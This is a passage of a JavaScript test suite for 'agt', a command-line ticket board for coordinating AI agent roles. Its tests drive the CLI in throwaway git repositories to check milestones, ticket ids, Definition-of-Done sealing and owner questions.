// Every test builds a throwaway git repository with a board and drives the
// real CLI against it. Nothing in this checkout is changed.
// The suite runs as the shards agt-1.test.mjs .. agt-6.test.mjs, in parallel:
// each takes every sixth test (SHARD=k/6), so a new test needs no placing.
// Run by itself, this file holds every test:
//   node --test --test-name-pattern='LIFE-T27' tests/agt.suite.mjs
import { test as nodeTest, after } from 'node:test';
const [SHARD, SHARDS] = (process.env.SHARD || '0/1').split('/').map(Number);
let seen = 0;
const test = (...a) => (seen++ % SHARDS === SHARD ? nodeTest(...a) : undefined);
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync, spawn } from 'node:child_process';
import net from 'node:net';
import http from 'node:http';
import { fileURLToPath } from 'node:url';
import { createHash } from 'node:crypto';

const AGT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'agt');
const made = [];
after(() => { for (const d of made) fs.rmSync(d, { recursive: true, force: true }); });
const tmpdir = (p) => {
  const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), p)));
  made.push(d);
  return d;
};
const CLAUDE = tmpdir('agt-claude-'); // no real transcripts are read

function sh(cwd, cmd, args, { input, env = {} } = {}) {
  const e = { ...process.env, AGT_VIEWER_PORT: 'off', AGT_CLAUDE_DIR: CLAUDE, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t', ...env };
  for (const k of ['AGT_HANDOFF', 'TMUX', 'TMUX_PANE', 'AGT_ROLE', 'AGT_AGENT', 'CLAUDE_SESSION_ID', 'CLAUDE_CODE_SESSION_ID', 'NODE_TEST_CONTEXT']) if (!(k in env)) delete e[k];
  const r = spawnSync(cmd, args, { cwd, encoding: 'utf8', input, env: e });
  return { code: r.status, out: (r.stdout || '') + (r.stderr || '') };
}

// A repo whose fast tests fail when app.txt contains BROKEN.
function repo(settings = {}) {
  const dir = tmpdir('agt-');
  const git = (...a) => sh(dir, 'git', a);
  git('init', '-q', '-b', 'main');
  fs.writeFileSync(path.join(dir, 'app.txt'), 'one\ntwo\nthree\n');
  fs.writeFileSync(path.join(dir, 'check.js'), "const fs=require('fs');process.exit(fs.readFileSync('app.txt','utf8').includes('BROKEN')?1:0)\n");
  fs.writeFileSync(path.join(dir, 't.test.mjs'), "import test from 'node:test';import assert from 'node:assert';import fs from 'node:fs';\ntest('stays whole', () => assert.ok(!fs.readFileSync('app.txt','utf8').includes('BROKEN'), 'app.txt is broken'));\ntest('always fine', () => {});\n");
  git('add', '-A');
  git('commit', '-qm', 'init');
  const k = (...a) => {
    const o = typeof a.at(-1) === 'object' ? a.pop() : {};
    const env = o.role ? { AGT_ROLE: o.role, AGT_AGENT: o.agent || `${o.role[0]}1` } : {};
    return sh(o.cwd || dir, AGT, a, { input: o.input, env: { ...env, ...(o.env || {}) } });
  };
  assert.equal(k('init', '--fast', 'node check.js', '--full', 'node --test t.test.mjs').code, 0);
  const f = path.join(dir, '.agent-tickets', 'settings.json');
  fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(fs.readFileSync(f, 'utf8')), ...settings }, null, 2));
  return { dir, git, k };
}

// Label fixtures are written as c('...') so this file itself holds no label.
const c = (text, mark = '//') => `${mark} ${text}`;
const W = { role: 'worker', agent: 'w1' };
const R = { role: 'reviewer', agent: 'r1' };
const idOf = (out) => out.match(/CREATED (\S+)/)[1];
const phase = (r, id) => r.k('ls', '--all').out.split('\n').find((l) => l.startsWith(id + ' '))?.split(' ').slice(1, 3).join(' ');
const ticketFile = (r, id) => r.k('show', id, '--path').out.trim();
const wtOf = (r, id) => path.join(r.dir, '.agent-tickets', 'worktrees', id);

function todo(r, title = 'Tambah baris', extra = []) {
  const ms = extra.includes('--milestone') || extra.includes('--same-as') ? [] : ['--milestone', 'next'];
  const o = r.k('new', title, '--todo', '--request', 'Baris baru ada di app.txt.', ...ms, ...extra);
  assert.equal(o.code, 0, o.out);
  return idOf(o.out);
}

function ready(r, id, { light = false, worker = W } = {}) {
  r.k('agent', id, 'worker', worker.agent);
  let o = r.k('propose', id, '--done-when', '- [ ] app.txt punya baris baru\n- [ ] check.js tetap hijau', '--out-of-scope', 'Tidak mengubah check.js', worker);
  assert.equal(o.code, 0, o.out);
  if (light) return assert.match(o.out, /READY/);
  r.k('agent', id, 'reviewer', 'r1');
  o = r.k('dod-verdict', id, 'agree', '--note', 'pas dengan Request', R);
  assert.match(o.out, /SEALED .*\nREADY/);
}

function started(r, id, opts) {
  ready(r, id, opts);
  const o = r.k('start', id);
  assert.equal(o.code, 0, o.out);
  return wtOf(r, id);
}

function commit(wt, file, text) {
  fs.writeFileSync(path.join(wt, file), text);
  sh(wt, 'git', ['add', '-A']);
  sh(wt, 'git', ['commit', '-qm', `edit ${file}`]);
}

function submitted(r, id, { file = 'app.txt', text = 'one\ntwo\nthree\nfour\n', opts } = {}) {
  const wt = started(r, id, opts);
  const w = opts?.worker || W;
  commit(wt, file, text);
  r.k('write', id, 'Handoff', 'Baris empat ditambah; check.js tidak berubah.', w);
  const o = r.k('submit', id, '--tests', 'node --test t.test.mjs', w);
  assert.equal(o.code, 0, o.out);
  return wt;
}

function passed(r, id, opts) {
  const wt = submitted(r, id, opts);
  const o = r.k('verdict', id, 'pass', '--note', '1: cat app.txt menunjukkan four', '--note', '2: node check.js exit 0', R);
  assert.match(o.out, /PASSED/);
  return wt;
}

// ----- LIFE-T1, LIFE-T2, MIL-5..8 -----

test('MIL-5 (§124): a ticket moved back to backlog leaves its milestone', () => {
  const r = repo();
  const id = todo(r, 'Balik');
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), /milestone: MS-/);
  assert.match(r.k('move', id, 'backlog', { role: 'analyst' }).out, /MOVED/);
  assert.doesNotMatch(fs.readFileSync(ticketFile(r, id), 'utf8'), /milestone: MS-/);
  // nor gets one back while it is there, and lends none to --same-as
  let o = r.k('set', id, 'milestone=next', { role: 'analyst' });
  assert.equal(o.code, 1);
  assert.match(o.out, /in backlog/);
  assert.equal(r.k('milestone', 'set', id, 'current', { role: 'analyst' }).code, 1);
  o = r.k('new', 'Ikut', '--todo', '--same-as', id, '--request', 'Ada.', { role: 'analyst' });
  assert.equal(o.code, 1);
  assert.match(o.out, /in backlog/);
  assert.doesNotMatch(fs.readFileSync(ticketFile(r, id), 'utf8'), /milestone: MS-/);
});

test('LIFE-T1/T2/T28: backlog needs only a title and has no milestone; todo needs Request and the milestone the owner chose (§124)', () => {
  const r = repo();
  const id = idOf(r.k('new', 'Celetukan', '--background', 'cuma ide').out);
  assert.equal(phase(r, id), 'backlog backlog');
  assert.doesNotMatch(fs.readFileSync(ticketFile(r, id), 'utf8'), /milestone: MS-/);
  let o = r.k('move', id, 'todo', '--milestone', 'next', { role: 'analyst' });
  assert.equal(o.code, 1);
  assert.match(o.out, /Request is empty/);
  assert.equal(r.k('write', id, 'Request', 'Ide itu jadi nyata.', { role: 'analyst' }).code, 0);
  // §124: the tool picks no milestone; the owner chose one
  o = r.k('move', id, 'todo', { role: 'analyst' });
  assert.equal(o.code, 1);
  assert.match(o.out, /--milestone/);
  assert.equal(phase(r, id), 'backlog backlog');
  o = r.k('new', 'Langsung', '--todo', '--request', 'Ada.', { role: 'analyst' });
  assert.equal(o.code, 1);
  assert.match(o.out, /milestone already chosen/);
  o = r.k('new', 'Nanti', '--milestone', 'next', { role: 'analyst' });
  assert.equal(o.code, 1);
  assert.match(o.out, /backlog ticket has no milestone/);
  o = r.k('move', id, 'todo', '--milestone', 'next', { role: 'analyst' });
  assert.match(o.out, /MOVED \S+ todo MS-\d{12}\b/);
  const ms1 = o.out.match(/MS-\d{12}/)[0];
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), new RegExp(`milestone: ${ms1}`));
  // a bug needs How to reproduce
  o = r.k('new', 'Bug', '--type', 'bug', '--todo', '--milestone', 'next', '--request', 'x', { role: 'analyst' });
  assert.match(o.out, /How to reproduce/);
  // MIL-7: the current one only when named
  const id3 = todo(r, 'Ketiga', ['--milestone', 'current']);
  assert.match(fs.readFileSync(ticketFile(r, id3), 'utf8'), new RegExp(`milestone: ${ms1}`));
  // MIL-11: moved any time
  const ms2 = r.k('milestone', 'new', { role: 'analyst' }).out.match(/MS-\d{12}/)[0];
  assert.match(r.k('milestone', 'set', id3, ms2, { role: 'analyst' }).out, new RegExp(`SET ${id3} milestone=${ms2}`));
  assert.match(r.k('status').out, new RegExp(`MILESTONE ${ms1} current`));
});

test('MIL-6/MIL-7/MIL-8: the tickets of one request share a milestone by its id; a ticket without one never enters the current one; ids are the minute and a count (§122)', () => {
  const r = repo();
  const msOf = (id) => fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  const before = new Date();
  // three tickets of one request: the first opens a milestone, the others name it
  const a = todo(r, 'Satu');
  const ms1 = msOf(a);
  const b = todo(r, 'Dua', ['--milestone', ms1]);
  const c2 = todo(r, 'Tiga', ['--same-as', a]);
  assert.equal(msOf(b), ms1);
  assert.equal(msOf(c2), ms1);
  assert.match(r.k('status').out, new RegExp(`MILESTONE ${ms1} current`));
  assert.match(r.k('new', 'X', '--todo', '--request', 'y', '--same-as', a, '--milestone', ms1).out, /not both/);
  // MIL-7: a later ticket with no milestone named never enters the current
  // one, even before work on it starts; its new milestone is named by the
  // same minute with the next count rather than a later minute
  const d = todo(r, 'Empat');
  const ms2 = msOf(d);
  assert.notEqual(ms2, ms1);
  started(r, a);
  assert.notEqual(msOf(todo(r, 'Empat lagi')), ms1);
  const minute = (dt) => `${String(dt.getFullYear() % 100).padStart(2, '0')}${String(dt.getMonth() + 1).padStart(2, '0')}${String(dt.getDate()).padStart(2, '0')}${String(dt.getHours()).padStart(2, '0')}${String(dt.getMinutes()).padStart(2, '0')}`;
  const allowed = new Set([minute(before), minute(new Date())]);
  for (const m of [ms1, ms2]) assert.match(m, /^MS-\d{12}$/);
  for (const m of [ms1, ms2]) assert.ok(allowed.has(m.slice(3, 13)), `${m} is not the creation minute`);
  if (ms1.slice(0, 13) === ms2.slice(0, 13)) assert.equal(ms2, `${ms1.slice(0, 13)}${String(Number(ms1.slice(13)) + 1).padStart(2, '0')}`);
  assert.equal(msOf(todo(r, 'Lima')), ms2);
  // a milestone made with agt milestone new is the default while it is empty
  const ms3 = r.k('milestone', 'new', { role: 'analyst' }).out.match(/MILESTONE-CREATED (\S+)/)[1];
  assert.equal(msOf(todo(r, 'Enam')), ms3);
  // a Shortcut label names a milestone by its 12-digit id
  fs.writeFileSync(path.join(r.dir, 'x.js'), c(`TechDebt Shortcut MS-261213120002: belum dioptimasi`) + '\n');
  assert.match(r.k('labels').out, /^DUE MS-261213120002 x\.js:1/m);
});

test('TKT-19 (§122): a ticket id is the minute and a count, only in the file name; doctor names a file that is no ticket', () => {
  const r = repo();
  const ids = ['Satu', 'Dua', 'Tiga'].map((t) => idOf(r.k('new', t, '--background', 'x').out));
  for (const id of ids) assert.match(id, /^\d{12}$/);
  const sorted = [...ids].sort();
  assert.deepEqual(ids, sorted);
  assert.equal(new Set(ids).size, 3);
  for (const id of ids) assert.ok(Number(id.slice(10)) >= 1, `${id} counts from 01`);
  if (ids[0].slice(0, 10) === ids[1].slice(0, 10)) assert.equal(Number(ids[1].slice(10)), Number(ids[0].slice(10)) + 1);
  const text = fs.readFileSync(ticketFile(r, ids[0]), 'utf8');
  assert.doesNotMatch(text, /^id:/m);
  assert.ok(path.basename(ticketFile(r, ids[0])).startsWith(`${ids[0]} `));
  // an old ticket written with an id: line loses it on its next save
  fs.writeFileSync(ticketFile(r, ids[1]), fs.readFileSync(ticketFile(r, ids[1]), 'utf8').replace(/^---\n/, `---\nid: ${ids[1]}\n`));
  assert.equal(r.k('write', ids[1], 'Background', 'baru', { role: 'analyst' }).code, 0);
  assert.doesNotMatch(fs.readFileSync(ticketFile(r, ids[1]), 'utf8'), /^id:/m);
  // a suffixed name from before §122 is not read as a ticket; doctor names it
  fs.writeFileSync(path.join(r.dir, '.agent-tickets', 'backlog', '261214113611-2 Lama.md'), '---\ntype: task\n---\n\n# Lama\n');
  const o = r.k('doctor');
  assert.equal(o.code, 1);
  assert.match(o.out, /FOUND \S*261214113611-2 Lama\.md: not named "<id> <title>\.md" with a 12-digit id/);
});

test('MIL-8/MIL-17 (§120): an unrelated ticket never lands in a split request\'s clean-up milestone', () => {
  const r = repo();
  const msOf = (id) => fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  const mk = (title) => r.k('milestone', 'new', '--title', title, { role: 'analyst' }).out.match(/MILESTONE-CREATED (\S+)/)[1];
  // a big request split over three milestones; work starts on the first
  const [m1, m2, m3] = [mk('Form'), mk('Daftar'), mk('Bersih-bersih')];
  const a = todo(r, 'Form', ['--milestone', m1]);
  todo(r, 'Daftar', ['--milestone', m2]);
  todo(r, 'Hapus kode lama', ['--milestone', m3]);
  started(r, a);
  // another request, no milestone named: not m2, not the clean-up m3, but a new one after them
  const other = msOf(todo(r, 'Permintaan lain'));
  assert.ok(![m1, m2, m3].includes(other), other);
  assert.ok(other > m3, `${other} is not after ${m3}`);
  // a second unrelated ticket joins that default-made milestone
  assert.equal(msOf(todo(r, 'Permintaan lain lagi')), other);
  // named, a ticket still goes into the split milestones
  assert.equal(msOf(todo(r, 'Daftar 2', ['--milestone', m2])), m2);
});

// ----- LIFE-T3, LIFE-T4, OWN-20 ids -----

test('LIFE-T3/T4: DoD worker dispatched, question waits for the owner, an answer by its id resumes it', () => {
  const r = repo();
  const id = todo(r);
  assert.match(r.k('next').out, new RegExp(`^DOD ${id} new model=sonnet$`, 'm'));
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('next').out, new RegExp(`WAIT ${id} worker w1\nBUSY`));
  let o = r.k('question', 'new', 'Warna apa yang dipakai?', '--ticket', id, W);
  assert.match(o.out, /ASKED \S+ Q1/);
  assert.match(r.k('next').out, new RegExp(`OWNER ${id} question`));
  assert.equal(r.k('propose', id, '--done-when', '- [ ] x', '--out-of-scope', 'y', W).code, 1);
  o = r.k('questions');
  const qid = o.out.match(new RegExp(`^(\\w{6}): ${id} Q1 \\[DoD stage\\] Warna apa yang dipakai\\?`, 'm'))?.[1];
  assert.ok(qid, o.out);
  const id2 = todo(r, 'Lain');
  r.k('agent', id2, 'worker', 'w2');
  r.k('question', 'new', 'Pertanyaan kedua', '--ticket', id2, { role: 'worker', agent: 'w2' });
  assert.match(r.k('questions').out, new RegExp(`: ${id2} Q1 \\[DoD stage\\] Pertanyaan kedua`, 'm'));
  // the worker cannot answer; the foreman records the owner's words by the item's id
  assert.equal(r.k('answer', id, 'Q1', 'biru', W).code, 6);
  // §121: no numbers; a number names nothing
  o = r.k('answer', '1', 'biru saja');
  assert.notEqual(o.code, 0);
  assert.match(o.out, /no numbers[^\n]*<ticket> Q<n>/);
  o = r.k('answer', `${id} Q1`, 'biru saja'); // the id as one word, copied from the viewer
  assert.match(o.out, new RegExp(`ANSWERED ${id} Q1`));
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), new RegExp(`- Q1 \\[answered\\] question ${qid}\n {2}→ answered \\S+ in question ${qid}`));
  assert.doesNotMatch(fs.readFileSync(ticketFile(r, id), 'utf8'), /Warna|biru/);
  assert.match(r.k('show', id).out, /Warna apa yang dipakai\?\n\nOwner's answer: "biru saja" \(owner, /);
  assert.doesNotMatch(r.k('questions').out, new RegExp(`${id} Q1`));
  assert.match(r.k('next').out, new RegExp(`DOD ${id} resume w1`));
});

// ----- LIFE-T5, LIFE-T6 -----

test('LIFE-T5: a prerequisite stop needs file:line, shows PREREQ, and blocked_by clears it', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('stop', id, '--prerequisite', 'tabel user', W).out, /--at <file:line>/);
  assert.match(r.k('stop', id, '--prerequisite', 'tabel user', '--at', 'app.txt:2', W).out, /STOPPED \S+ prerequisite/);
  assert.match(r.k('next').out, new RegExp(`PREREQ ${id}: tabel user \\(app.txt:2\\)`));
  const pre = todo(r, 'Prasyarat');
  r.k('set', id, `blocked_by=${pre}`, { role: 'analyst' });
  assert.equal(phase(r, id), 'todo blocked');
  assert.match(r.k('propose', id, '--done-when', '- [ ] x', '--out-of-scope', 'y', W).out, /waits for/);
  // the prerequisite is worked first
  assert.match(r.k('next').out.split('\n')[0], new RegExp(`DOD ${pre}`));
});

test('DOD-34: a long Done when is pointed out to the DoD reviewer; a returned ticket can still be split', () => {
  const r = repo();
  const id = todo(r, 'Besar');
  r.k('agent', id, 'worker', 'w1');
  r.k('propose', id, '--done-when', `- [ ] ${'panjang sekali '.repeat(300)}`, '--out-of-scope', 'lain', W);
  r.k('agent', id, 'reviewer', 'r1');
  assert.match(r.k('brief', id, '--role', 'reviewer', R).out, /LONG DONE WHEN: 1 lines, \d+ characters/);
  r.k('dod-verdict', id, 'return', '--note', 'too big: dua bagian', R);
  assert.match(r.k('brief', id, '--role', 'worker', W).out, /Returned as \*\*too big\*\*/);
  assert.match(r.k('stop', id, '--split', 'dua bagian', W).out, /STOPPED/);
});

test('LIFE-T6: a split request; the analyst splits into todo tickets in the same milestone', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  r.k('stop', id, '--split', 'dua pekerjaan', W);
  assert.match(r.k('next').out, new RegExp(`SPLIT ${id}: dua pekerjaan`));
  const o = r.k('split', id, 'Bagian dua', 'Bagian dua jadi.', { role: 'analyst' });
  assert.match(o.out, new RegExp(`SPLIT ${id} into \\S+`));
  const part = o.out.match(/into (\S+)/)[1];
  const ms = (x) => fs.readFileSync(ticketFile(r, x), 'utf8').match(/milestone: (\S+)/)[1];
  assert.equal(ms(part), ms(id));
  assert.match(fs.readFileSync(ticketFile(r, part), 'utf8'), new RegExp(`related: \\[${id}\\]`));
  assert.equal(phase(r, id), 'todo dod-stage');
  // AGT-40: the related ticket's worker is used again, but not for two
  // tickets in one pass (§119): w1 goes back to its own ticket first
  assert.match(r.k('next').out, new RegExp(`DOD ${id} resume w1\nDOD ${part} new model=sonnet \\(related worker w1 goes to ${id} now; or wait for it, AGT-43\\)$`, 'm'));
});

// ----- LIFE-T7..T11, DOD-21, DOD-32 -----

test('LIFE-T7..T10: proposed DoD, two returns go to the owner, the owner agrees and it is sealed', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('propose', id, '--done-when', 'tanpa centang', '--out-of-scope', 'x', W).out, /lines to tick/);
  const prop = () => r.k('propose', id, '--done-when', '- [ ] app.txt punya baris baru', '--out-of-scope', 'x', W);
  assert.match(prop().out, /PROPOSED/);
  assert.match(r.k('next').out, new RegExp(`REVIEW ${id} dod new`));
  assert.match(r.k('dod-verdict', id, 'return', '--note', 'terlalu kosong', R).out, /no reviewer is recorded/);
  r.k('agent', id, 'reviewer', 'r1');
  assert.match(r.k('dod-verdict', id, 'return', '--note', 'terlalu kosong', R).out, /RETURNED \S+ 1\/2/);
  assert.match(r.k('next').out, new RegExp(`DOD ${id} resume w1`));
  prop();
  assert.match(r.k('dod-verdict', id, 'return', '--note', 'masih kosong', R).out, /OWNER \S+ dod/);
  assert.match(r.k('next').out, new RegExp(`OWNER ${id} dod`));
  assert.match(r.k('questions').out, /DoD not agreed after two round trips/);
  // OPEN-26: retry gives two more round trips
  assert.match(r.k('owner', id, 'retry', '--words', 'perjelas baris satu').out, /RETRY/);
  assert.match(r.k('next').out, new RegExp(`DOD ${id} resume w1`));
  prop();
  assert.match(r.k('dod-verdict', id, 'return', '--note', 'lagi', R).out, /RETURNED \S+ 1\/2/);
  prop();
  assert.match(r.k('dod-verdict', id, 'return', '--note', 'lagi', R).out, /OWNER \S+ dod/);
  assert.equal(r.k('owner', id, 'agree', '--words', 'sudah cukup', W).code, 6);
  const o = r.k('owner', id, 'agree', '--words', 'sudah cukup');
  assert.match(o.out, /SEALED \S+ [0-9a-f]{16}\nREADY/);
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), /^ready: true$/m);
  assert.match(r.k('history', id).out, /seal print=[0-9a-f]{16} via=owner/);
});

test('LIFE-T10 then T11: agree seals; a light ticket is sealed as soon as its DoD is written', () => {
  const r = repo();
  const id = todo(r);
  ready(r, id);
  assert.match(r.k('show', id, '--state').out, /SEAL [0-9a-f]{16} intact/);
  const light = todo(r, 'Ganti warna', ['--light']);
  ready(r, light, { light: true });
  assert.equal(phase(r, light), 'todo ready');
  assert.match(r.k('history', light).out, /seal print=\S+ via=light/);
});

// ----- LIFE-T12 -----

test('LIFE-T12: start needs ready, blocked_by done and room under max_parallel; the worktree leaves the board out', () => {
  const r = repo({ max_parallel: 1 });
  const a = todo(r, 'A');
  assert.match(r.k('start', a).out, /not ready/);
  const b = todo(r, 'B');
  ready(r, b, { worker: { role: 'worker', agent: 'w2' } });
  r.k('set', b, `blocked_by=${a}`, { role: 'analyst' });
  assert.match(r.k('start', b).out, new RegExp(`waits for ${a}`));
  const wt = started(r, a);
  assert.ok(fs.existsSync(path.join(wt, 'app.txt')));
  assert.ok(!fs.existsSync(path.join(wt, '.agent-tickets')));
  assert.equal(phase(r, a), 'in_progress working');
  const c = todo(r, 'C');
  ready(r, c, { worker: { role: 'worker', agent: 'w3' } });
  assert.match(r.k('start', c).out, /max_parallel is 1/);
  assert.match(r.k('next').out, new RegExp(`WORK ${a} resume w1 started`));
  assert.doesNotMatch(r.k('next').out, /START/);
});

// ----- LIFE-T13, LIFE-T14 -----

test('LIFE-T13: in the work stage only a Gap waits for the owner; submit is refused meanwhile', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  assert.match(r.k('question', 'new', 'boleh?', '--ticket', id, W).out, /only a Gap about money, data or access/);
  assert.match(r.k('question', 'new', 'refund dua kali?', '--ticket', id, '--gap', 'K7M2QX', W).out, /ASKED \S+ Q1/);
  assert.match(r.k('next').out, new RegExp(`OWNER ${id} question`));
  commit(wt, 'app.txt', 'one\nfour\n');
  r.k('write', id, 'Handoff', 'x', W);
  assert.match(r.k('submit', id, '--tests', 'none', W).out, /waits for the owner/);
  r.k('answer', id, 'Q1', 'tidak boleh');
  assert.match(r.k('next').out, new RegExp(`WORK ${id} resume w1 owner answered`));
});

// §113: a Gap asked in a ticket and its label in the owner queue are one item.
test('§113, §121: a Gap question from before §126 (text in the ticket, "(Gap id)") is still one item under the label id; an answer by either id marks both', () => {
  const r = repo();
  const id = todo(r);
  started(r, id);
  const old = (tid, text) => {
    const f = ticketFile(r, tid);
    fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace(/## Questions\n/, `## Questions\n\n- Q1 [open] ${text}\n`));
  };
  const g = r.k('label-id').out.trim();
  fs.writeFileSync(path.join(r.dir, 'gap.js'), c(`Gap ${g}: refund dua kali boleh? (${id})`) + '\n');
  if (!/## Questions/.test(fs.readFileSync(ticketFile(r, id), 'utf8'))) fs.appendFileSync(ticketFile(r, id), '\n## Questions\n');
  old(id, `refund dua kali? (Gap ${g})`);
  const itemLines = () => r.k('questions').out.split('\n').filter((l) => !/^(HOLDS WORK|TO REVIEW|TOTAL|Name each)/.test(l) && l);
  let items = itemLines();
  assert.equal(items.length, 1, items.join('\n'));
  assert.equal(items[0], `${g}: ${id} Q1 [work stage] refund dua kali? (Gap ${g}); the Gap label stands at gap.js:1`);
  assert.equal(r.k('next').out.split('\n').filter((l) => l.startsWith('OWNER ')).length, 1);
  assert.match(r.k('status').out, /^OWNER 1 item\(s\) hold work \(1 ticket\(s\) wait for the owner\), 0 to review/m);
  const hook = sh(r.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r.dir }) }).out;
  assert.match(hook, /1 item\(s\) wait for the owner/);
  assert.match(r.k('answer', id, 'Q1', 'tidak boleh').out, new RegExp(`ANSWERED ${id} Q1[^\\n]*\\nANSWERED label ${g}`));
  assert.match(r.k('show', id).out, /Q1 \[answered\] refund dua kali\? .*\n\s+→ "tidak boleh"/);
  assert.match(r.k('labels').out, new RegExp(`^ANSWERED Gap ${g} gap\\.js:1: owner said "tidak boleh"`, 'm'));
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.ok(!fs.existsSync(path.join(r.dir, '.agent-tickets', 'questions')), 'old data is not migrated');
  // answering by the label id answers the old ticket question too
  const id2 = todo(r, 'Kedua');
  started(r, id2, { worker: { role: 'worker', agent: 'w2' } });
  const g2 = r.k('label-id').out.trim();
  fs.appendFileSync(path.join(r.dir, 'gap.js'), c(`Gap ${g2}: data pelanggan disimpan berapa lama?`) + '\n');
  if (!/## Questions/.test(fs.readFileSync(ticketFile(r, id2), 'utf8'))) fs.appendFileSync(ticketFile(r, id2), '\n## Questions\n');
  old(id2, `berapa lama? (Gap ${g2})`);
  assert.match(r.k('answer', g2, 'setahun').out, new RegExp(`ANSWERED label ${g2}[^\\n]*\\nANSWERED ${id2} Q1`));
  assert.match(r.k('show', id2).out, /Q1 \[answered\]/);
  assert.equal(r.k('questions').out.trim(), 'NONE');
});

// ----- §126: questions/ -----

const qFiles = (r) => {
  const d = path.join(r.dir, '.agent-tickets', 'questions');
  return fs.existsSync(d) ? fs.readdirSync(d) : [];
};
const qText = (r, id) => fs.readFileSync(path.join(r.dir, '.agent-tickets', 'questions', qFiles(r).find((f) => f.startsWith(id))), 'utf8');

test('§126, OWN-21/24/26: a question from the conversation waits, is answered, offers a ticket, and stays until it has one or the owner says none', () => {
  const r = repo();
  let o = r.k('question', 'new', 'Perlukah Admin bisa membuat akun Admin baru?', '--detail', '-', { input: 'Contoh: Admin kedua direkrut.\n\n- A. dari dashboard: praktis\n- B. lewat developer: aman\n\nSaran: B.\n' });
  assert.equal(o.code, 0, o.out);
  const id = o.out.match(/QUESTION (\w{6}) recorded/)[1];
  assert.equal(qFiles(r).length, 1);
  assert.match(qText(r, id), /answered:\nticket:\n---\n\n# Perlukah Admin bisa membuat akun Admin baru\?\n\nContoh: Admin kedua direkrut\./);
  o = r.k('questions');
  assert.match(o.out, new RegExp(`^WAITING FOR YOUR ANSWER 1: questions no ticket waits on\\n${id}: Perlukah Admin`, 'm'));
  assert.doesNotMatch(o.out, /HOLDS WORK/);
  assert.match(r.k('status').out, /^OWNER 0 item\(s\) hold work \(0 ticket\(s\) wait for the owner\), 1 more waiting for an answer, 0 to review/m);
  assert.match(r.k('question', 'show', id).out, /waiting for the owner's answer\nFILE .*\nPerlukah[^]*Saran: B\./);
  // no ticket choice before the answer
  o = r.k('question', 'ticket', id, 'none', '--words', 'tidak');
  assert.equal(o.code, 1);
  assert.match(o.out, /not answered yet/);
  o = r.k('answer', id, 'perlu, dari dashboard saja');
  assert.match(o.out, new RegExp(`^ANSWERED question ${id}\\nOFFER ${id}: no ticket holds this answer`));
  assert.match(qText(r, id), /answered: \d{4}-\d\d-\d\d\nticket:\n---[^]*## Answer\n\n"perlu, dari dashboard saja" \(owner, /);
  o = r.k('questions');
  assert.match(o.out, new RegExp(`^ANSWERED, NOT YET A TICKET 1:[^\\n]*\\n${id}: Perlukah Admin bisa membuat akun Admin baru\\? => "perlu, dari dashboard saja"`, 'm'));
  assert.doesNotMatch(o.out, /WAITING FOR YOUR ANSWER/);
  assert.match(r.k('status').out, /1 answered and not yet a ticket/);
  assert.equal(r.k('answer', id, 'lain lagi').code, 1);
  // it becomes tickets: several may be linked, each must exist
  assert.notEqual(r.k('question', 'ticket', id, '999999999999').code, 0);
  const t1 = idOf(r.k('new', 'Layar Admin baru', '--background', `dari question ${id}`).out);
  const t2 = idOf(r.k('new', 'Hak Admin utama', '--background', `dari question ${id}`).out);
  assert.match(r.k('question', 'ticket', id, t1).out, new RegExp(`QUESTION ${id}: ticket ${t1}$`, 'm'));
  assert.match(r.k('question', 'ticket', id, t2).out, new RegExp(`QUESTION ${id}: ticket ${t1}, ${t2}`));
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.match(r.k('question', 'ls').out, new RegExp(`^${id} \\[ticketed\\]`, 'm'));
  o = r.k('question', 'ticket', id, 'none', '--words', 'batal');
  assert.equal(o.code, 1);
  // the other way out: no ticket needed, in the owner's words
  const id2 = r.k('question', 'new', 'Perlukah mode gelap?').out.match(/QUESTION (\w{6})/)[1];
  r.k('answer', id2, 'tidak perlu');
  o = r.k('question', 'ticket', id2, 'none');
  assert.equal(o.code, 1);
  assert.match(o.out, /owner's words are needed/);
  assert.match(r.k('question', 'ticket', id2, 'none', '--words', 'tidak perlu').out, /no ticket needed/);
  assert.match(qText(r, id2), /\nticket: none\n/);
  assert.equal(r.k('questions').out.trim(), 'NONE');
});

test('§126, review 1: a Gap still in main, and a question from the conversation, stay listed when the ticket that asked is cancelled', () => {
  const r = repo();
  const id = r.k('question', 'new', 'Perlukah ekspor PDF?').out.match(/QUESTION (\w{6})/)[1];
  const only = r.k('question', 'new', 'Sementara').out.match(/QUESTION (\w{6})/)[1];
  const t = idOf(r.k('new', 'Laporan', '--background', 'x').out);
  // the conversation question gains a ticket, which is then cancelled
  const qdir = path.join(r.dir, '.agent-tickets', 'questions');
  const link = (qid) => {
    const f = path.join(qdir, fs.readdirSync(qdir).find((n) => n.startsWith(qid)));
    fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace(/^ticket:.*$/m, `ticket: [${t}]`));
  };
  link(id);
  // a question born with that ticket only (no free birth in the board log) leaves with it
  link(only);
  const blog = path.join(r.dir, '.agent-tickets', 'log', 'board.jsonl');
  fs.writeFileSync(blog, fs.readFileSync(blog, 'utf8').split('\n').map((l) => (l.includes(`"id":"${only}"`) ? l.replace('"event":"question-new"', '"event":"question-new","tickets":["x"]') : l)).join('\n'));
  // a Gap label in main's code whose question was asked by that ticket
